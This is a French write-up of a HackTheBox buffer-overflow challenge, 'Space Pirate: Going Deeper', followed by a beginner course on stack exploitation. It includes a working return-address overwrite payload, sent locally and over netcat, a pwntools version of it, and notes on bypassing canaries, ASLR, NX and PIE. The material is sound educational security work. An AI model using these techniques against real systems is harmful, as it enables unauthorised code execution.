# Space Pirate: Going Deeper

## Objectif

Ce challenge nous présente un binaire ELF 64-bit avec une vulnérabilité de **buffer overflow**. Notre mission est d'exploiter cette faille pour obtenir le flag sans avoir besoin de connaître le mot de passe administrateur.

## Analyse Initiale

### Contenu du Challenge

```bash
$ unzip pwn_sp_going_deeper.zip
Archive:  pwn_sp_going_deeper.zip
   creating: challenge/
  inflating: challenge/sp_going_deeper
   creating: challenge/glibc/
  inflating: challenge/glibc/libc.so.6
  inflating: challenge/glibc/ld-linux-x86-64.so.2
 extracting: challenge/flag.txt

```

### Analyse du Binaire

```bash
$ file sp_going_deeper
sp_going_deeper: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter ./glibc/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=9f094957db0c2401b2ba895893f94941d618463e, not stripped

$ checksec sp_going_deeper
[*] '/path/to/sp_going_deeper'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    No canary found  ← VULNÉRABILITÉ !
    NX:       NX enabled
    PIE:      No PIE (0x400000)
    RUNPATH:  b'./glibc/'

```

**Points clés de l'analyse :**

- **No canary found** : Aucune protection contre les buffer overflows
- **No PIE** : Les adresses sont fixes, facilitant l'exploitation
- **NX enabled** : La pile n'est pas exécutable (on ne peut pas y injecter du shellcode)

## Reconnaissance du Programme

### Test Initial

```bash
$ ./sp_going_deeper
[Affichage ASCII d'un ordinateur]

[*] Safety mechanisms are enabled!
[*] Values are set to: a = [1], b = [2], c = [3].
[*] If you want to continue, disable the mechanism or login as admin.

1. Disable mechanisms 
2. Login 
3. Exit 
>> 1

[*] Input: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa...

[-] Authentication failed!
[!] For security reasons, you are logged out..

Illegal instruction

```

**Observation importante :** Le programme crash avec "Illegal instruction" après notre input, indiquant un buffer overflow !

## Analyse avec Radare2

### Découverte des Fonctions

```bash
$ r2 sp_going_deeper
[0x004007a0]> aaaaa  # Analyse complète
[0x004007a0]> afl     # Liste des fonctions
0x004009e9   18 350   sym.admin_panel
0x00400b47    1 84    main

```

### Analyse du Code Principal

La fonction `main` appelle `admin_panel` qui contient :

1. Un menu avec 3 options
2. Une lecture d'input vulnérable : `read(0, buf, 0x39)` sur un buffer de taille limitée
3. **Une fonction secrète qui affiche le flag !**

### Le Saint Graal : La Fonction Secrète

```
0x00400b12    lea rdi, str.cat_flag       ; "cat flag*"
0x00400b19    call sym.imp.system         ; system("cat flag*")

```

**Cette adresse `0x00400b12` est notre objectif !**

## Développement de l'Exploit

### Étape 1 : Trouver l'Offset du Buffer Overflow

Création d'un payload cyclique pour identifier où nous contrôlons `RIP` :

```bash
$ echo -en "1\n$(cyclic 1024)" > payload
$ gdb sp_going_deeper
gef➤  r < payload

```

**Résultat dans GDB :**

```
$rbp : 0x7661616175616161 ("aaauaaav"?)

```

Le registre `RBP` contient nos données ! Calculons l'offset :

```bash
$ cyclic -l aaav
81

```

L'offset est **85 bytes** (81 + 4 pour atteindre l'adresse de retour).

### Étape 2 : Construction de l'Exploit

Notre payload final :

```
[Option menu: "1\n"] + [Padding: 85 bytes] + [Adresse cible: 0x400b12]

```

```bash
$ echo -en "1\n$(cyclic 85)\x12\x0b\x40\x00\x00\x00\x00\x00" > payload

```

**Explication :**

- `1\n` : Sélectionne l'option 1 du menu
- `cyclic 85` : Remplit le buffer jusqu'à l'adresse de retour
- `\x12\x0b\x40\x00\x00\x00\x00\x00` : Adresse `0x400b12` en little-endian (64-bit)

### Étape 3 : Test Local

```bash
gef➤  r < payload
[...]
[-] Authentication failed!
[!] For security reasons, you are logged out..
HTB{f4k3_fl4g_4_t35t1ng}  ← SUCCESS !

```

## Exploitation à Distance

```bash
$ echo -en "1\n$(cyclic 85)\x12\x0b\x40\x00\x00\x00\x00\x00" | nc [IP] [PORT]
[...]
HTB{REDACTED}

```

## Flag Obtenu

**HTB{REDACTED}**

---

# Cours : Les Buffer Overflows - Guide Complet pour Débutants

## Qu'est-ce qu'un Buffer Overflow ?

Un **buffer overflow** (débordement de tampon) survient lorsqu'un programme écrit plus de données dans un buffer qu'il ne peut en contenir. En C, les buffers sont des zones mémoire fixes, et écrire au-delà provoque l'écrasement de données adjacentes en mémoire.

### Exemple Vulnérable

```c
char buffer[64];
gets(buffer);  // Dangereux ! Pas de limite de taille

```

## Organisation de la Mémoire (Stack)

La pile (stack) en x86-64 ressemble à ceci (du haut vers le bas) :

```
Adresses hautes
┌─────────────────┐
│   Arguments     │
├─────────────────┤
│ Adresse retour  │ ← Notre cible !
├─────────────────┤
│      RBP        │ ← Base pointer
├─────────────────┤
│   Variables     │
│    locales      │ ← Buffer vulnérable ici
├─────────────────┤
│      ...        │
└─────────────────┘
Adresses basses

```

## Types d'Attaques par Buffer Overflow

### 1. **Return Address Overwrite** (notre cas)

- **But :** Modifier l'adresse de retour de la fonction
- **Effet :** Rediriger l'exécution vers du code existant
- **Technique :** ROP (Return Oriented Programming)

### 2. **Shellcode Injection**

- **But :** Injecter et exécuter du code malveillant
- **Prérequis :** Stack exécutable (NX disabled)
- **Plus complexe** mais plus puissant

## Outils Essentiels

### 1. **GDB avec GEF**

```bash
# Installation
bash -c "$(curl -fsSL http://gef.blah.cat/sh)"

# Utilisation
gdb ./programme
gef➤ r < payload
gef➤ info registers  # Voir les registres

```

### 2. **pwntools (Python)**

```python
from pwn import *

# Génération de payload cyclique
payload = cyclic(100)

# Calcul d'offset
offset = cyclic_find("aaab")

# Construction d'exploit
p = remote("ip", port)
p.sendline("1")
p.send(b"A" * 85 + p64(0x400b12))

```

### 3. **Radare2**

```bash
r2 ./programme
[0x00400000]> aaaaa    # Analyse complète
[0x00400000]> afl      # Liste des fonctions
[0x00400000]> pdf@main # Désassemble main
[0x00400000]> /c cat   # Cherche "cat"

```

## Protections Modernes

### 1. **Stack Canaries**

- **Principe :** Valeur secrète placée avant l'adresse de retour
- **Détection :** Vérifiée avant le retour de fonction
- **Bypass :** Leak du canary, format string bugs

### 2. **ASLR (Address Space Layout Randomization)**

- **Principe :** Randomise les adresses mémoire
- **Impact :** Rend l'exploitation plus difficile
- **Bypass :** Information leaks, ROP gadgets

### 3. **NX Bit (No Execute)**

- **Principe :** Marque certaines zones comme non-exécutables
- **Impact :** Empêche l'exécution de shellcode sur la stack
- **Bypass :** ROP, JOP (Jump Oriented Programming)

### 4. **PIE (Position Independent Executable)**

- **Principe :** Le code du programme est aussi randomisé
- **Impact :** Les adresses des fonctions changent
- **Bypass :** Information leaks pour calculer la base

## Techniques d'Exploitation Avancées

### 1. **ROP (Return Oriented Programming)**

Utilise des "gadgets" (fins d'instructions) existants :

```
# Gadget 1
pop rdi
ret

# Gadget 2
pop rsi
ret

# Fonction système
system

```

### 2. **Format String Attacks**

Exploit des fonctions comme `printf` mal utilisées :

```c
printf(user_input);  // Vulnérable !
// Correct : printf("%s", user_input);

```

### 3. **Heap Exploitation**

Attaques sur l'allocation dynamique (malloc/free).

## Méthodologie d'Exploitation

### Phase 1 : Reconnaissance

1. **Analyse statique** : `file`, `checksec`, `strings`
2. **Désassemblage** : `r2`, `ghidra`, `ida`
3. **Test dynamique** : Identifier les inputs vulnérables

### Phase 2 : Développement

1. **Fuzzing** : Tester différentes tailles d'input
2. **Calcul d'offset** : Déterminer où nous contrôlons quoi
3. **Identification de cibles** : Fonctions intéressantes, gadgets ROP

### Phase 3 : Exploitation

1. **Construction du payload** : Assembler l'exploit
2. **Test local** : Vérifier que ça fonctionne
3. **Exploitation distante** : Adapter pour l'environnement cible

## Exercices Pratiques

### Niveau Débutant

1. **Stack0-6** de Phoenix/Protostar
2. **PicoCTF Binary Exploitation**
3. **OverTheWire Narnia**

### Niveau Intermédiaire

1. **ROP Emporium**
2. **HTB Pwn Challenges**
3. **pwnable.kr**

### Niveau Avancé

1. **Modern binary exploitation (MBE)**
2. **Kernel exploitation**
3. **Browser exploitation**

## Ressources Supplémentaires

### Livres

- "The Shellcoder's Handbook" - Koziol et al.
- "Hacking: The Art of Exploitation" - Jon Erickson
- "Binary Analysis Cookbook" - Michael Born

### Cours en Ligne

- "Modern Binary Exploitation" - RPISEC
- "Azeria Labs ARM Exploitation"
- "LiveOverflow Binary Exploitation"

### CTF et Plateformes

- **HackTheBox** : Challenges pwn réalistes
- **TryHackMe** : Parcours guidés
- **PicoCTF** : Challenges éducatifs

---

## Conseils pour Débuter

1. **Commencez simple** : Maîtrisez les stack overflows basiques avant les techniques avancées
2. **Pratiquez régulièrement** : L'exploitation binaire demande de la pratique
3. **Lisez le code** : Comprenez ce que fait le programme avant de l'exploiter
4. **Documentez vos exploits** : Gardez trace de vos méthodes
5. **Rejoignez la communauté** : Discord, forums, CTF teams

**Rappelez-vous :** L'exploitation binaire est un art qui demande patience et persévérance. Chaque challenge résolu vous rapproche de la maîtrise !

---

*Ce writeup et cours ont été créés dans un but éducatif. Utilisez ces connaissances de manière éthique et légale uniquement.*